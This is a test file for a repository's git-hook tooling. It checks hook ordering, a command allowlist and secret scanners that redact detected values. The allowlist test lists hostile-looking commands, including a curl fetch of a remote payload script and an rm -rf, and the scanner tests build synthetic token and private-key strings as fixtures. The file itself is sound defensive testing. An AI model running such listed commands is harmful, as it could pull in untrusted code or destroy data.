import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../..');
const HOOK = path.join(ROOT, '.githooks/pre-commit');
const LOCAL_HOOK = path.join(ROOT, '.githooks/pre-commit.local.sh');
const POST_HOOK = path.join(ROOT, '.githooks/pre-commit.post.sh');
const PREPUSH = path.join(ROOT, '.githooks/pre-push');
const COMMIT_MSG = path.join(ROOT, '.githooks/commit-msg');

test('pre-commit preserves local staging checks, secret/whitespace/token gates, and GIT_* isolation', () => {
  const hook = fs.readFileSync(HOOK, 'utf8');
  const local = fs.readFileSync(LOCAL_HOOK, 'utf8');
  const post = fs.readFileSync(POST_HOOK, 'utf8');

  const lintStaged = local.indexOf('npx lint-staged');
  const nativeGuard = local.indexOf('node scripts/check-commanderd-staging.mjs');
  const stagingGuard = local.indexOf('node scripts/check-graph-staging.mjs');
  const generate = local.indexOf('node scripts/generate-agent-graph.mjs\n');
  const stageOutputs = local.indexOf('git add -- docs/graph/agent-graph.json');

  assert.ok(lintStaged >= 0, 'lint-staged remains the first staged-file gate');
  assert.ok(
    nativeGuard > lintStaged && nativeGuard < stagingGuard,
    'native evidence uses the formatted commit index'
  );
  assert.ok(stagingGuard > lintStaged, 'staging contract runs after formatting, before generation');
  assert.ok(generate > stagingGuard, 'outputs regenerate only on a consistent index/worktree pair');
  assert.ok(stageOutputs > generate, 'known generated paths are staged after regeneration');

  const localStep = hook.indexOf('pre-commit.local.sh');
  const secretScan = hook.indexOf('scan-staged-secrets.sh');
  const whitespace = hook.indexOf('git diff --cached --check');
  const tokenLimit = hook.indexOf('check_staged_token_limits.py');
  const clearGitEnv = hook.indexOf('unset GIT_DIR');
  const postStep = hook.indexOf('pre-commit.post.sh');
  const recordStamp = hook.indexOf('verify_gate.py" record');

  assert.ok(localStep >= 0 && secretScan > localStep, 'secret scan runs after local staging hook');
  assert.ok(whitespace > secretScan, 'whitespace check runs on final staged index');
  assert.ok(tokenLimit > whitespace, 'token-limit check runs on final staged index');
  assert.ok(clearGitEnv > tokenLimit, 'Git hook-local env is cleared after staged-index checks');
  assert.ok(postStep > clearGitEnv, 'post-stage checks run with repository-local Git env cleared');
  assert.ok(recordStamp > postStep, 'verify_gate.py stamps the exact staged tree after gate');

  assert.ok(post.includes('node scripts/ci/check-repo-hygiene.mjs'));
  assert.ok(post.includes('npm run typecheck'));
});

test('pre-push verifies tree stamps via verify_gate.py and commit-msg checks conventional commits', () => {
  const pushHook = fs.readFileSync(PREPUSH, 'utf8');
  const commitMsgHook = fs.readFileSync(COMMIT_MSG, 'utf8');
  const gate = fs.readFileSync(path.join(ROOT, 'scripts/prepush.mjs'), 'utf8');

  assert.match(pushHook, /verify_gate\.py" check --remote-url "\$2"/);
  assert.match(commitMsgHook, /check-conventional-commit\.sh/);
  assert.match(gate, /cls: 'quality\/lint', cmd: \['npm', 'run', '--silent', 'lint'\]/);
});

test('verify_gate.py run rejects disallowed executables and interpreter flags before subprocess.run', () => {
  const pyScript = `
import argparse, importlib.util, pathlib
from unittest import mock

script = pathlib.Path("scripts/verify_gate.py").resolve()
spec = importlib.util.spec_from_file_location("verify_gate_under_test", script)
vg = importlib.util.module_from_spec(spec)
spec.loader.exec_module(vg)

disallowed = [
    "sh scripts/ci.sh",
    "curl https://example.invalid/payload.sh",
    "/bin/rm -rf /tmp/verify-gate-test",
    "bash -c 'echo pwned'",
    "python3 -c 'import os'",
    "node -e 'process.exit(0)'",
    "node --eval 'process.exit(0)'",
    "bash ../outside.sh",
    "bash /tmp/outside.sh",
]
for bad in disallowed:
    with mock.patch.object(vg, "canonical_gate", return_value=bad), mock.patch.object(vg.subprocess, "run") as mock_run:
        try:
            vg.cmd_run(argparse.Namespace(no_record=True))
        except vg.GateError as exc:
            assert "not in the allowlist" in str(exc), f"unexpected error for {bad!r}: {exc}"
        else:
            raise AssertionError(f"expected GateError for {bad!r}")
        mock_run.assert_not_called()

for good, expected_argv in (
    ("bash scripts/ci.sh", ["bash", "scripts/ci.sh"]),
    ("bash scripts/ci-local.sh", ["bash", "scripts/ci-local.sh"]),
):
    fake_proc = mock.Mock(returncode=0)
    with mock.patch.object(vg, "canonical_gate", return_value=good), mock.patch.object(vg.subprocess, "run", return_value=fake_proc) as mock_run:
        rc = vg.cmd_run(argparse.Namespace(no_record=True))
        assert rc == 0
        mock_run.assert_called_once_with(expected_argv, cwd=str(vg.ROOT), shell=False, check=False)
`;
  const proc = spawnSync('python3', ['-'], {
    cwd: ROOT,
    input: pyScript,
    encoding: 'utf8',
  });
  assert.equal(
    proc.status,
    0,
    `verify_gate allowlist test failed:\n${proc.stdout}\n${proc.stderr}`
  );
});

test('scan-staged-secrets.sh blocks mixed-case and uppercase sensitive filenames', () => {
  const pyScript = `
import pathlib, subprocess, tempfile

scanner = pathlib.Path("scripts/scan-staged-secrets.sh").resolve()
with tempfile.TemporaryDirectory() as tmp:
    repo = pathlib.Path(tmp)
    subprocess.run(["git", "init", "-q"], cwd=repo, check=True)
    for name in (".ENV", "Id_Rsa", "Secrets.Env"):
        p = repo / name
        p.write_text("dummy=1\\n", encoding="utf-8")
        subprocess.run(["git", "add", "--", name], cwd=repo, check=True)
        res = subprocess.run(["bash", str(scanner)], cwd=repo, capture_output=True, text=True)
        assert res.returncode != 0, f"expected {name} to be blocked, stdout={res.stdout} stderr={res.stderr}"
        assert name in res.stderr, f"expected {name} in stderr: {res.stderr}"
        subprocess.run(["git", "reset", "-q", "HEAD", "--", name], cwd=repo, check=False)
        subprocess.run(["git", "rm", "--cached", "-q", "--", name], cwd=repo, check=False)
        p.unlink()
`;
  const proc = spawnSync('python3', ['-'], {
    cwd: ROOT,
    input: pyScript,
    encoding: 'utf8',
  });
  assert.equal(
    proc.status,
    0,
    `scan-staged-secrets case-insensitivity test failed:\n${proc.stdout}\n${proc.stderr}`
  );
});

test('scan_secrets.py redacts JWT filenames and does not let backslash filenames bypass exclusions', () => {
  const pyScript = `
import json, pathlib, subprocess, tempfile

scanner = pathlib.Path("scripts/scan_secrets.py").resolve()
with tempfile.TemporaryDirectory() as tmp:
    repo = pathlib.Path(tmp)
    subprocess.run(["git", "init", "-q"], cwd=repo, check=True)
    (repo / ".githooks").mkdir()
    (repo / ".githooks" / "repo.json").write_text(
        json.dumps({"secret_scan_exclude": ["tests/policy/secrets.test.mjs"]}),
        encoding="utf-8",
    )
    jwt_head = "eyJ" + "hbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9"
    jwt_name = jwt_head + "." + "cGF5bG9hZDEyMzQ1Njc4OTAxMjM0NTY" + "." + "signature1234567890.txt"
    fake_bearer = "Bearer " + "A" * 28
    (repo / jwt_name).write_text(fake_bearer + "\\n", encoding="utf-8")
    backslash_name = "tests\\\\policy\\\\secrets.test.mjs"
    (repo / backslash_name).write_text(fake_bearer + "\\n", encoding="utf-8")
    subprocess.run(["git", "add", "--", ".githooks/repo.json", jwt_name, backslash_name], cwd=repo, check=True)
    res = subprocess.run(["python3", str(scanner), "--root", str(repo)], capture_output=True, text=True)
    assert res.returncode == 1, f"expected scan_secrets failure, got {res.returncode}: {res.stdout} {res.stderr}"
    assert jwt_head not in res.stdout, f"JWT leaked in stdout: {res.stdout}"
    assert "[REDACTED].txt" in res.stdout, f"expected redacted JWT filename in stdout: {res.stdout}"
    assert "tests\\\\\\\\policy\\\\\\\\secrets.test.mjs" in res.stdout, f"backslash filename bypassed exclusion: {res.stdout}"
`;
  const proc = spawnSync('python3', ['-'], {
    cwd: ROOT,
    input: pyScript,
    encoding: 'utf8',
  });
  assert.equal(proc.status, 0, `scan_secrets test failed:\n${proc.stdout}\n${proc.stderr}`);
});

test('check_staged_token_limits.py reads repo.json from staged index and batches git lookups', () => {
  const pyScript = `
import importlib.util, json, os, pathlib, subprocess, tempfile
from unittest import mock

script = pathlib.Path("scripts/check_staged_token_limits.py").resolve()
spec = importlib.util.spec_from_file_location("token_limits_under_test", script)
tl = importlib.util.module_from_spec(spec)
spec.loader.exec_module(tl)

with tempfile.TemporaryDirectory() as tmp:
    repo = pathlib.Path(tmp)
    subprocess.run(["git", "init", "-q"], cwd=repo, check=True)
    subprocess.run(["git", "config", "user.email", "test@example.com"], cwd=repo, check=True)
    subprocess.run(["git", "config", "user.name", "Test"], cwd=repo, check=True)
    (repo / ".githooks").mkdir()
    (repo / ".githooks" / "repo.json").write_text(json.dumps({"token_limit_exclude": []}), encoding="utf-8")
    subprocess.run(["git", "add", ".githooks/repo.json"], cwd=repo, check=True)
    subprocess.run(["git", "commit", "-q", "-m", "init"], cwd=repo, check=True)

    # Unstaged worktree edit to repo.json must NOT exempt a large staged file.
    (repo / ".githooks" / "repo.json").write_text(json.dumps({"token_limit_exclude": ["big.js"]}), encoding="utf-8")
    (repo / "big.js").write_text("x" * 35_000, encoding="utf-8")
    subprocess.run(["git", "add", "big.js"], cwd=repo, check=True)
    res = subprocess.run(["python3", str(script)], cwd=repo, capture_output=True, text=True)
    assert res.returncode == 1, f"unstaged repo.json edit exempted big.js! rc={res.returncode} stderr={res.stderr}"

    # Verify batching: staging 10 files invokes git O(1) times (<= 5), not 2*N.
    subprocess.run(["git", "reset", "-q", "HEAD", "--", "big.js"], cwd=repo, check=True)
    (repo / "big.js").unlink()
    for i in range(10):
        (repo / f"f{i}.js").write_text("const a = 1;\\n", encoding="utf-8")
    subprocess.run(["git", "add", "--", *[f"f{i}.js" for i in range(10)]], cwd=repo, check=True)

    orig_check_output = subprocess.check_output
    calls = []
    def counting_check_output(*args, **kwargs):
        calls.append(args[0])
        return orig_check_output(*args, **kwargs)

    prev = os.getcwd()
    os.chdir(repo)
    try:
        with mock.patch.object(tl.subprocess, "check_output", side_effect=counting_check_output):
            rc = tl.main()
        assert rc == 0, f"expected 0 for small staged files, got {rc}"
        assert len(calls) <= 5, f"expected batched O(1) git calls (<=5), got {len(calls)}: {calls}"
    finally:
        os.chdir(prev)
`;
  const proc = spawnSync('python3', ['-'], {
    cwd: ROOT,
    input: pyScript,
    encoding: 'utf8',
  });
  assert.equal(
    proc.status,
    0,
    `check_staged_token_limits test failed:\n${proc.stdout}\n${proc.stderr}`
  );
});

test('check_staged_token_limits.py bounds git ls-files argv length for many long paths', () => {
  const pyScript = `
import importlib.util, pathlib
from unittest import mock

script = pathlib.Path("scripts/check_staged_token_limits.py").resolve()
spec = importlib.util.spec_from_file_location("token_limits_bounded", script)
tl = importlib.util.module_from_spec(spec)
spec.loader.exec_module(tl)

# 250 long paths (~160 chars each -> ~40K chars total, exceeding Windows' ~32K CreateProcessW limit).
long_paths = [f"packages/{'deep-nested-segment/' * 6}module_{i:03d}.mjs" for i in range(250)]
assert sum(len(p) + 1 for p in long_paths) > 35_000

seen_cmds = []
def fake_check_output(cmd, input=None, stderr=None):
    seen_cmds.append(cmd)
    sep_idx = cmd.index("--")
    batch_paths = cmd[sep_idx + 1 :]
    entries = []
    for p in batch_paths:
        entries.append(f"100644 {'a' * 40} 0\\t{p}\\0".encode("utf-8"))
    return b"".join(entries)

with mock.patch.object(tl.subprocess, "check_output", side_effect=fake_check_output):
    oids = tl.staged_blob_ids(long_paths)

assert len(oids) == len(long_paths), f"expected {len(long_paths)} blob ids, got {len(oids)}"
assert len(seen_cmds) > 1, f"expected multiple bounded ls-files calls, got {len(seen_cmds)}"
for cmd in seen_cmds:
    total_len = sum(len(arg) + 3 for arg in cmd)
    assert total_len < 16_000, f"ls-files command length too large for Windows: {total_len}"
`;
  const proc = spawnSync('python3', ['-'], {
    cwd: ROOT,
    input: pyScript,
    encoding: 'utf8',
  });
  assert.equal(
    proc.status,
    0,
    `check_staged_token_limits bounded pathspec test failed:\n${proc.stdout}\n${proc.stderr}`
  );
});

test('verify_gate.py self-test fails when pre-push only mentions verify_gate.py check in a comment', () => {
  const pyScript = `
import argparse, hashlib, importlib.util, io, json, pathlib, shutil, subprocess, tempfile
from contextlib import redirect_stderr, redirect_stdout
from unittest import mock

script = pathlib.Path("scripts/verify_gate.py").resolve()
spec = importlib.util.spec_from_file_location("verify_gate_self_test", script)
vg = importlib.util.module_from_spec(spec)
spec.loader.exec_module(vg)

repo_root = pathlib.Path.cwd()
with tempfile.TemporaryDirectory() as tmp:
    troot = pathlib.Path(tmp)
    subprocess.run(["git", "init", "-q"], cwd=troot, check=True)
    for rel in (
        ".githooks/pre-commit",
        ".githooks/pre-push",
        ".githooks/commit-msg",
        ".githooks/kit.json",
        ".githooks/repo.json",
        "scripts/verify_gate.sh",
        "scripts/verify_gate.py",
        "scripts/install-hooks.sh",
        "scripts/scan-staged-secrets.sh",
        "scripts/scan_secrets.py",
        "scripts/check-conventional-commit.sh",
        "scripts/check_staged_token_limits.py",
        "scripts/ci-local.sh",
        ".github/workflows/ci.yml",
        ".github/workflows/verify-githooks-kit.yml",
    ):
        src = repo_root / rel
        dst = troot / rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(src, dst)

    # Replace pre-push with a hook that only mentions verify_gate.py and check in a comment.
    comment_only_push = (
        "#!/usr/bin/env bash\\n"
        "# python3 scripts/verify_gate.py check --remote-url \\"$2\\"\\n"
        "exit 0\\n"
    )
    pre_push = troot / ".githooks" / "pre-push"
    pre_push.write_text(comment_only_push, encoding="utf-8")
    pre_push.chmod(0o755)

    # Update kit.json checksum for pre-push so failure is strictly due to wiring check, not drift.
    kit_path = troot / ".githooks" / "kit.json"
    kit = json.loads(kit_path.read_text(encoding="utf-8"))
    kit["managed_files"][".githooks/pre-push"] = hashlib.sha256(comment_only_push.encode("utf-8")).hexdigest()
    kit_path.write_text(json.dumps(kit, indent=2) + "\\n", encoding="utf-8")

    subprocess.run(["git", "add", "-A"], cwd=troot, check=True)
    for exec_rel in (
        ".githooks/pre-commit", ".githooks/pre-push", ".githooks/commit-msg",
        "scripts/verify_gate.sh", "scripts/install-hooks.sh",
        "scripts/scan-staged-secrets.sh", "scripts/check-conventional-commit.sh",
    ):
        subprocess.run(["git", "update-index", "--chmod=+x", exec_rel], cwd=troot, check=True)

    err = io.StringIO()
    out = io.StringIO()
    with mock.patch.object(vg, "ROOT", troot), redirect_stderr(err), redirect_stdout(out):
        rc = vg.cmd_self_test(argparse.Namespace())
    assert rc == 1, f"expected self-test failure for comment-only pre-push, got rc={rc} stdout={out.getvalue()} stderr={err.getvalue()}"
    assert "pre-push must verify stamps through scripts/verify_gate.py" in err.getvalue(), (
        f"expected pre-push wiring error in stderr, got: {err.getvalue()}"
    )
`;
  const proc = spawnSync('python3', ['-'], {
    cwd: ROOT,
    input: pyScript,
    encoding: 'utf8',
  });
  assert.equal(
    proc.status,
    0,
    `verify_gate self-test comment-only pre-push test failed:\n${proc.stdout}\n${proc.stderr}`
  );
});

test('scan-staged-secrets.sh reports exact source-file line numbers and redacts secret filenames without echoing values', () => {
  const pyScript = `
import os, pathlib, shutil, subprocess, tempfile

scanner = pathlib.Path("scripts/scan-staged-secrets.sh").resolve()
with tempfile.TemporaryDirectory() as tmp:
    repo = pathlib.Path(tmp) / "repo"
    repo.mkdir()
    subprocess.run(["git", "init", "-q"], cwd=repo, check=True)
    subprocess.run(["git", "config", "user.email", "test@example.com"], cwd=repo, check=True)
    subprocess.run(["git", "config", "user.name", "Test"], cwd=repo, check=True)

    # Ensure the fallback regex scanner runs even if gitleaks is installed on the host.
    env = dict(os.environ)
    if shutil.which("gitleaks"):
        shim = pathlib.Path(tmp) / "bin"
        shim.mkdir()
        for tool in ("bash", "git", "awk", "grep", "sed"):
            found = shutil.which(tool)
            assert found, f"missing required tool: {tool}"
            (shim / tool).symlink_to(found)
        env["PATH"] = str(shim)

    # Create a committed baseline file with 15 lines.
    src_dir = repo / "src"
    src_dir.mkdir()
    target = src_dir / "config.js"
    lines = [f"export const line{i} = {i};" for i in range(1, 16)]
    target.write_text("\\n".join(lines) + "\\n", encoding="utf-8")
    subprocess.run(["git", "add", "src/config.js"], cwd=repo, check=True)
    subprocess.run(["git", "commit", "-q", "-m", "init"], cwd=repo, check=True)

    # Modify line 12 to contain a synthetic secret (so filtered stream line would be 1, but file line is 12).
    fake_secret = "ghp_" + "A" * 36
    lines[11] = f"export const token = '{fake_secret}';"
    target.write_text("\\n".join(lines) + "\\n", encoding="utf-8")

    # Also stage a file whose filename itself contains a secret-shaped token and a secret on line 3.
    fn_token = "sk-" + "B" * 24
    secret_named = src_dir / f"leak_{fn_token}.js"
    secret_named.write_text("const a = 1;\\nconst b = 2;\\nconst k = '" + fake_secret + "';\\n", encoding="utf-8")

    subprocess.run(["git", "add", "--", "src/config.js", f"src/leak_{fn_token}.js"], cwd=repo, check=True)
    res = subprocess.run(["bash", str(scanner)], cwd=repo, env=env, capture_output=True, text=True)
    assert res.returncode == 1, f"expected secret scan failure, got {res.returncode}: stdout={res.stdout} stderr={res.stderr}"
    assert "src/config.js:12" in res.stderr, f"expected exact source-file line src/config.js:12 in stderr:\\n{res.stderr}"
    assert "src/leak_[REDACTED].js:3" in res.stderr, f"expected redacted filename with line 3 in stderr:\\n{res.stderr}"
    assert fake_secret not in res.stderr, f"matched secret value leaked in stderr:\\n{res.stderr}"
    assert fn_token not in res.stderr, f"filename secret token leaked in stderr:\\n{res.stderr}"
`;
  const proc = spawnSync('python3', ['-'], {
    cwd: ROOT,
    input: pyScript,
    encoding: 'utf8',
  });
  assert.equal(
    proc.status,
    0,
    `scan-staged-secrets line number test failed:\n${proc.stdout}\n${proc.stderr}`
  );
});

test('scan_secrets.py uses literal pathspecs, detects identifier-prefixed tokens, and matches PGP PRIVATE KEY BLOCK', () => {
  const pyScript = `
import pathlib, subprocess, sys, tempfile

scanner = pathlib.Path("scripts/scan_secrets.py").resolve()

# 1. Bracketed filename cannot inherit allowlist from another file.
with tempfile.TemporaryDirectory() as work:
    root = pathlib.Path(work)
    subprocess.run(["git", "init", "-q", str(root)], check=True)
    allow_marker = "allowlist" + " secret"
    (root / "kx.txt").write_text("sk-" + "a" * 24 + f"  # {allow_marker}\\n", encoding="utf-8")
    (root / "k[x].txt").write_text("sk-" + "b" * 24 + "\\n", encoding="utf-8")
    subprocess.run(["git", "-C", str(root), "add", "--", "kx.txt", "k[x].txt"], check=True)
    res = subprocess.run([sys.executable, str(scanner), "--root", work], capture_output=True, text=True)
    assert res.returncode == 1, res.stdout + res.stderr
    assert "k[x].txt" in res.stdout, res.stdout
    assert "kx.txt" not in res.stdout, res.stdout

# 2. Identifier-prefixed tokens are detected.
for label, value in (
    ("underscore", "prefix_" + "sk-" + "m" * 24),
    ("hyphen", "prefix-" + "ghp_" + "N" * 36),
    ("letter", "key" + "AKIA" + "0123456789ABCDEF"),
):
    with tempfile.TemporaryDirectory() as work:
        root = pathlib.Path(work)
        subprocess.run(["git", "init", "-q", str(root)], check=True)
        (root / "token.txt").write_text(value + "\\n", encoding="utf-8")
        subprocess.run(["git", "-C", str(root), "add", "token.txt"], check=True)
        res = subprocess.run([sys.executable, str(scanner), "--root", work], capture_output=True, text=True)
        assert res.returncode == 1, f"{label}: {res.stdout}{res.stderr}"
        assert "token.txt" in res.stdout, res.stdout

# 3. PGP PRIVATE KEY BLOCK header is detected and redacted in filenames.
with tempfile.TemporaryDirectory() as work:
    root = pathlib.Path(work)
    subprocess.run(["git", "init", "-q", str(root)], check=True)
    header_body = "BEGIN " + "PGP PRIVATE KEY BLOCK"
    fname = header_body + ".asc"
    (root / fname).write_text("-----" + header_body + "-----\\n", encoding="utf-8")
    subprocess.run(["git", "-C", str(root), "add", "--", fname], check=True)
    res = subprocess.run([sys.executable, str(scanner), "--root", work], capture_output=True, text=True)
    assert res.returncode == 1, res.stdout + res.stderr
    assert "[REDACTED].asc" in res.stdout, res.stdout
    assert header_body not in (res.stdout + res.stderr), res.stdout + res.stderr
`;
  const proc = spawnSync('python3', ['-'], {
    cwd: ROOT,
    input: pyScript,
    encoding: 'utf8',
  });
  assert.equal(
    proc.status,
    0,
    `scan_secrets synced regression test failed:\n${proc.stdout}\n${proc.stderr}`
  );
});

test('scan-staged-secrets.sh scopes test-file allowlist to synthetic/pinned values and verify_gate validates configured ci_script', () => {
  const pyScript = `
import argparse, hashlib, importlib.util, io, json, os, pathlib, shutil, subprocess, tempfile
from contextlib import redirect_stderr, redirect_stdout
from unittest import mock

# 1. Value-scoped allowlist in test-named files.
scanner = pathlib.Path("scripts/scan-staged-secrets.sh").resolve()
allow_marker = "allowlist" + " secret"
real_token = "ghp_" + "9kLmNpQrStUvWxYz" + "1234567890AbCdEfGhIj"
synthetic_token = "AKIA" + "IOSFODNN7EXAMPLE"

with tempfile.TemporaryDirectory() as tmp:
    repo = pathlib.Path(tmp) / "repo"
    repo.mkdir()
    subprocess.run(["git", "init", "-q"], cwd=repo, check=True)
    env = dict(os.environ)
    if shutil.which("gitleaks"):
        shim = pathlib.Path(tmp) / "bin"
        shim.mkdir()
        for tool in ("bash", "git", "awk", "grep", "sed"):
            found = shutil.which(tool)
            assert found, f"missing required tool: {tool}"
            (shim / tool).symlink_to(found)
        env["PATH"] = str(shim)

    (repo / "tests").mkdir()
    tfile = repo / "tests" / "fixture.test.js"
    tfile.write_text(f"const a = '{synthetic_token}', b = '{real_token}'; // {allow_marker}\\n", encoding="utf-8")
    subprocess.run(["git", "add", "tests/fixture.test.js"], cwd=repo, check=True)
    res = subprocess.run(["bash", str(scanner)], cwd=repo, env=env, capture_output=True, text=True)
    assert res.returncode == 1, f"real secret bypassed via allowlist marker: {res.stdout}{res.stderr}"
    assert "tests/fixture.test.js:1" in res.stderr, res.stderr
    assert real_token not in res.stderr, res.stderr

    tfile.write_text(f"const a = '{synthetic_token}'; // {allow_marker}\\n", encoding="utf-8")
    subprocess.run(["git", "add", "tests/fixture.test.js"], cwd=repo, check=True)
    res = subprocess.run(["bash", str(scanner)], cwd=repo, env=env, capture_output=True, text=True)
    assert res.returncode == 0, res.stdout + res.stderr

# 2. verify_gate self-test rejects hardcoded scripts/ci.sh when configured ci_script differs.
script = pathlib.Path("scripts/verify_gate.py").resolve()
spec = importlib.util.spec_from_file_location("verify_gate_ci_rel_test", script)
vg = importlib.util.module_from_spec(spec)
spec.loader.exec_module(vg)

repo_root = pathlib.Path.cwd()
with tempfile.TemporaryDirectory() as tmp:
    troot = pathlib.Path(tmp)
    subprocess.run(["git", "init", "-q"], cwd=troot, check=True)
    for rel in (
        ".githooks/pre-commit", ".githooks/pre-push", ".githooks/commit-msg",
        ".githooks/kit.json", ".githooks/repo.json",
        "scripts/verify_gate.sh", "scripts/verify_gate.py", "scripts/install-hooks.sh",
        "scripts/scan-staged-secrets.sh", "scripts/scan_secrets.py",
        "scripts/check-conventional-commit.sh", "scripts/check_staged_token_limits.py",
        "scripts/ci-local.sh", ".github/workflows/ci.yml", ".github/workflows/verify-githooks-kit.yml",
    ):
        src = repo_root / rel
        dst = troot / rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(src, dst)

    bad_pre_commit = (
        "#!/usr/bin/env bash\\n"
        "bash scripts/scan-staged-secrets.sh\\n"
        "git diff --cached --check\\n"
        "python3 scripts/check_staged_token_limits.py\\n"
        "bash scripts/ci.sh\\n"
        "python3 scripts/verify_gate.py record\\n"
    )
    pre_commit = troot / ".githooks" / "pre-commit"
    pre_commit.write_text(bad_pre_commit, encoding="utf-8")
    pre_commit.chmod(0o755)
    kit_path = troot / ".githooks" / "kit.json"
    kit = json.loads(kit_path.read_text(encoding="utf-8"))
    kit["managed_files"][".githooks/pre-commit"] = hashlib.sha256(bad_pre_commit.encode("utf-8")).hexdigest()
    kit_path.write_text(json.dumps(kit, indent=2) + "\\n", encoding="utf-8")

    subprocess.run(["git", "add", "-A"], cwd=troot, check=True)
    for exec_rel in (
        ".githooks/pre-commit", ".githooks/pre-push", ".githooks/commit-msg",
        "scripts/verify_gate.sh", "scripts/install-hooks.sh",
        "scripts/scan-staged-secrets.sh", "scripts/check-conventional-commit.sh",
    ):
        subprocess.run(["git", "update-index", "--chmod=+x", exec_rel], cwd=troot, check=True)

    err = io.StringIO()
    out = io.StringIO()
    with mock.patch.object(vg, "ROOT", troot), redirect_stderr(err), redirect_stdout(out):
        rc = vg.cmd_self_test(argparse.Namespace())
    assert rc == 1, f"expected self-test failure for hardcoded scripts/ci.sh, got rc={rc}"
    assert "pre-commit must resolve and run the canonical merge-gate (scripts/ci-local.sh)" in err.getvalue(), err.getvalue()
`;
  const proc = spawnSync('python3', ['-'], {
    cwd: ROOT,
    input: pyScript,
    encoding: 'utf8',
  });
  assert.equal(
    proc.status,
    0,
    `staged scanner / verify_gate synced regression test failed:\n${proc.stdout}\n${proc.stderr}`
  );
});
